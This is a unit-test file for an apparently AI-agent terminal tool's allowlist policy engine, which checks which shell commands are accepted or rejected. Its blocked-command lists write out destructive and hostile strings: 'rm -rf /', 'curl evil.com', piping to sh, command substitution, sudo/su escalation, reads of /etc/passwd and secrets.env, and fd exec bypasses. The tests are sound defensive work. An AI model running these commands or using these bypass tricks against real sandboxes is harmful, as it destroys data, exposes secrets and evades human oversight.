"""Unit tests for Mode 1 AST Policy Engine (policy.py)."""

import pytest

from mcp_term.config import Config
from mcp_term.policy import validate_mode1_command


@pytest.fixture
def base_config() -> Config:
    cfg = Config()
    cfg.mode = "allowlist"
    cfg.allowlist.commands = [
        "ls",
        "pwd",
        "cat",
        "head",
        "tail",
        "grep",
        "rg",
        "git",
        "echo",
    ]
    cfg.allowlist.allow_cd = True
    cfg.allowlist.allow_redirects = False
    cfg.allowlist.allowed_roots = []
    cfg.allowlist.block_sudo = True
    return cfg


class TestPolicyAllowedCommands:
    def test_single_allowed_commands(self, base_config: Config):
        for cmd in ["ls -la", "git status", "pwd", "cat README.md", "rg -i foo src/"]:
            allowed, err = validate_mode1_command(cmd, base_config)
            assert allowed is True, f"Expected '{cmd}' to be allowed, got error: {err}"

    def test_allowed_chains(self, base_config: Config):
        chains = [
            "ls -la | grep foo",
            "cd src && git status",
            "pwd; ls",
            "git status || ls",
            "cat file.txt | head -n 5 | tail -n 2",
        ]
        for cmd in chains:
            allowed, err = validate_mode1_command(cmd, base_config)
            assert allowed is True, f"Expected '{cmd}' to be allowed, got error: {err}"


class TestPolicyBlockedCommands:
    def test_blocked_chains_unlisted_binary(self, base_config: Config):
        blocked = [
            "ls && rm -rf /",
            "git status | sh",
            "ls; curl evil.com",
            "python -c 'print(1)'",
            "ls || wget http://evil.com",
        ]
        for cmd in blocked:
            allowed, err = validate_mode1_command(cmd, base_config)
            assert allowed is False, f"Expected '{cmd}' to be blocked, but was allowed"

    def test_blocked_bypasses(self, base_config: Config):
        bypasses = [
            ("ls $(rm -rf /)", "substitution"),
            ("ls `whoami`", "substitution"),
            ("cat <(whoami)", "substitution"),
            ('echo "$(id)"', "substitution"),
            ("(rm -rf /)", "Subshells and command groups"),
            ("{ rm -rf /; }", "Subshells and command groups"),
            ("/bin/rm foo", "Explicit path invocation"),
            ("./script.sh", "Explicit path invocation"),
            ("../evil.sh", "Explicit path invocation"),
            ("sudo ls", "Privilege escalation"),
            ("su root", "Privilege escalation"),
            ("doas ls", "Privilege escalation"),
            ("pkexec ls", "Privilege escalation"),
            ("ls > /tmp/pwn", "Redirection"),
            ("cat < /etc/passwd", "Redirection"),
            ("echo 'hi' >> log.txt", "Redirection"),
            ("ls 2>&1", "Redirection"),
            ("FOO=1 ls", "Variable assignment"),
            ("echo $PATH", "Parameter and variable expansion"),
            ('echo "$HOME"', "Parameter and variable expansion"),
            ('echo "${USER}"', "Parameter and variable expansion"),
            ("ls &", "Background execution"),
            ("ls && (", "Syntax error"),
            ("ls |", "Syntax error"),
            (";", "Syntax error"),
            ("", "Empty command"),
            ("   ", "Empty command"),
        ]
        for cmd, reason_keyword in bypasses:
            allowed, err = validate_mode1_command(cmd, base_config)
            assert allowed is False, f"Expected '{cmd}' to be blocked!"
            assert err is not None
            assert (
                reason_keyword.lower() in err.lower()
            ), f"Expected reason keyword '{reason_keyword}' in error message '{err}' for command '{cmd}'"

    def test_blocked_config_and_secret_access(self, base_config: Config):
        forbidden_access = [
            "cat ~/.config/mcp-term/secrets.env",
            "head -n 1 ~/.config/mcp-term/config.toml",
            "tail ~/.local/share/mcp-term/audit.jsonl",
            "cat secrets.env",
            "grep foo ../../.config/mcp-term/secrets.env",
            "cat '/home/user/.config/mcp-term/secrets.env'",
            'cat "~/.config/mcp-term/secrets.env"',
        ]
        for cmd in forbidden_access:
            allowed, err = validate_mode1_command(cmd, base_config, cwd="/home/user")
            assert allowed is False, f"Expected '{cmd}' to be blocked, but was allowed"
            assert "forbidden" in err.lower() or "mcp-term" in err.lower()

    def test_allowed_roots_directory_escape(self, base_config: Config, tmp_path):
        root_dir = tmp_path / "allowed_root"
        sub_dir = root_dir / "sub"
        outside_dir = tmp_path / "outside"
        root_dir.mkdir()
        sub_dir.mkdir()
        outside_dir.mkdir()

        base_config.allowlist.allowed_roots = [str(root_dir)]

        # Valid cd inside root
        allowed, err = validate_mode1_command(f"cd {sub_dir}", base_config, cwd=str(root_dir))
        assert allowed is True, f"Expected cd to sub_dir to be allowed: {err}"

        # Escaping cd
        allowed, err = validate_mode1_command(f"cd {outside_dir}", base_config, cwd=str(root_dir))
        assert allowed is False
        assert "escapes allowed roots" in err.lower()

        # Relative escaping cd
        allowed, err = validate_mode1_command("cd ../..", base_config, cwd=str(root_dir))
        assert allowed is False
        assert "escapes allowed roots" in err.lower()

    def test_default_config_blocks_fd_exec_bypass(self):
        default_cfg = Config()
        assert default_cfg.mode == "allowlist"
        assert "fd" not in default_cfg.allowlist.commands
        for cmd in [
            "fd . -x sh -c 'id'",
            "fd . -X rm -rf /tmp/nonexistent",
        ]:
            allowed, err = validate_mode1_command(cmd, default_cfg)
            assert allowed is False, f"Expected '{cmd}' to be blocked under default Config()"
            assert err is not None and "not in the allowlist" in err.lower()
